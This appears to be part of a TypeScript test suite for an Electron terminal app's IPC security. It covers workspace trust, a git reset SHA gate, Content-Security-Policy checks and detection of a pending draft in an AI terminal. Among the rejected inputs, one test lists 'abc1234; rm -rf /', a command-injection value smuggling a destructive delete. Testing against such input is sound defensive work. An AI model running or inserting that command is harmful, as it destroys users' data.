  it('blocks allowlisted command from an untrusted workspace', async () => {
    process.env.TERMPOLIS_TEST_TRUST = 'deny'
    mockExecSync.mockClear()
    mockExecFileSync.mockClear()
    const r = await invoke('swarm:run-command', { cwd: '/untrusted', command: 'npm test' })
    delete process.env.TERMPOLIS_TEST_TRUST
    expect(r.success).toBe(false)
    expect(r.error).toContain('Workspace not trusted')
    expect(mockExecSync).not.toHaveBeenCalled()
    expect(mockExecFileSync).not.toHaveBeenCalled()
  })

  it('allows command when workspace is explicitly trusted via IPC', async () => {
    mockExecSync.mockClear()
    mockExecFileSync.mockClear()
    mockExecFileSync.mockReturnValue(Buffer.from('ok'))
    mockExecSync.mockReturnValue(Buffer.from('ok'))
    // Explicit trust via IPC — no dialog needed
    const trustResp = await invoke('workspace:trust', { cwd: '/trusted-repo' })
    expect(trustResp.success).toBe(true)
    // Verify it shows up in list
    const listResp = await invoke('workspace:list-trusted', {})
    expect(listResp.data.some((p: string) => p.includes('trusted-repo'))).toBe(true)
    const r = await invoke('swarm:run-command', { cwd: '/trusted-repo', command: 'npm test' })
    expect(r.success).toBe(true)
  })

  it('revoke-trust removes a previously trusted folder', async () => {
    await invoke('workspace:trust', { cwd: '/tmp-trust' })
    expect((await invoke('workspace:is-trusted', { cwd: '/tmp-trust' })).data).toBe(true)
    await invoke('workspace:revoke-trust', { cwd: '/tmp-trust' })
    expect((await invoke('workspace:is-trusted', { cwd: '/tmp-trust' })).data).toBe(false)
  })
})

describe('IPC handler security — git:reset-hard SHA gate still intact', () => {
  it.each([
    '',
    'abc', // too short
    'zzzzzzz', // non-hex
    'abc1234; rm -rf /',
    'a'.repeat(41), // too long
  ])('rejects sha="%s"', async (sha) => {
    mockExecFileSync.mockClear()
    const r = await invoke('git:reset-hard', { cwd: '/r', sha })
    expect(r.success).toBe(false)
    expect(r.error).toBe('Invalid SHA')
    expect(mockExecFileSync).not.toHaveBeenCalled()
  })
})

describe('CSP is present in renderer index.html', () => {
  it('index.html declares a Content-Security-Policy meta tag', async () => {
    const fs = await vi.importActual<typeof import('fs')>('fs')
    const path = await vi.importActual<typeof import('path')>('path')
    const html = fs.readFileSync(
      path.join(process.cwd(), 'src', 'renderer', 'index.html'),
      'utf8',
    )
    expect(html).toMatch(/Content-Security-Policy/i)
    // Strict script-src: 'self' plus ONLY 'wasm-unsafe-eval' (lets the voice
    // worker compile onnxruntime-web WASM — WASM compilation only, not JS eval).
    // Bare 'unsafe-eval' (arbitrary JS) and 'unsafe-inline' remain forbidden.
    const scriptSrc = html.match(/script-src([^;]*);/)?.[1] ?? ''
    expect(scriptSrc).toContain("'self'")
    expect(scriptSrc).not.toContain("'unsafe-inline'")
    expect(scriptSrc.replace(/'wasm-unsafe-eval'/g, '')).not.toContain('unsafe-eval')
    // Blocks inline object/embed (Flash-era attack vectors)
    expect(html).toMatch(/object-src\s+'none'/)
    // Prevents <base> injection hijacking relative URLs
    expect(html).toMatch(/base-uri\s+'self'/)
  })
})

// ---------------------------------------------------------------------------
// aiSecurity:input-pending — "is the user mid-sentence?"
//
// Anything that writes to a terminal the user did not ask for (the compaction
// re-prime) must check this first. writeToTerminal APPENDS AT THE CURSOR and the
// line buffer lives inside the agent's TUI, so an unprompted write that lands while
// the user is typing gets concatenated onto their draft. This handler exposes the
// input-staging shadow copy — the only signal we have for "there is an unsubmitted
// draft" — so the re-prime can defer instead of clobbering it.
// ---------------------------------------------------------------------------
describe('aiSecurity:input-pending', () => {
  // terminal:write is registered with ipcMain.on (not .handle), so pull it off the mock.
  async function write(id: string, data: string) {
    const { ipcMain } = (await import('electron')) as any
    const h = ipcMain.on.mock.calls.find((c: any[]) => c[0] === 'terminal:write')?.[1]
    if (!h) throw new Error('terminal:write handler not registered')
    h({}, { id, data })
  }
  const pending = (id: string) => invoke('aiSecurity:input-pending', { id })

  it('is false for a terminal nobody has typed into', async () => {
    expect(await pending('ip-unknown')).toEqual({ success: true, data: false })
  })

  it('goes true while a draft is un-submitted, and false again on Enter', async () => {
    const id = 'ip-1'
    await write(id, 'claude\r') // flags it as an AI terminal; the \r submits, so staging is clear
    expect(await pending(id)).toEqual({ success: true, data: false })

    await write(id, 'how do I fix the flaky') // mid-sentence — a re-prime here would land on this
    expect(await pending(id)).toEqual({ success: true, data: true })

    await write(id, '\r') // submitted → staging resets
    expect(await pending(id)).toEqual({ success: true, data: false })
  })
})
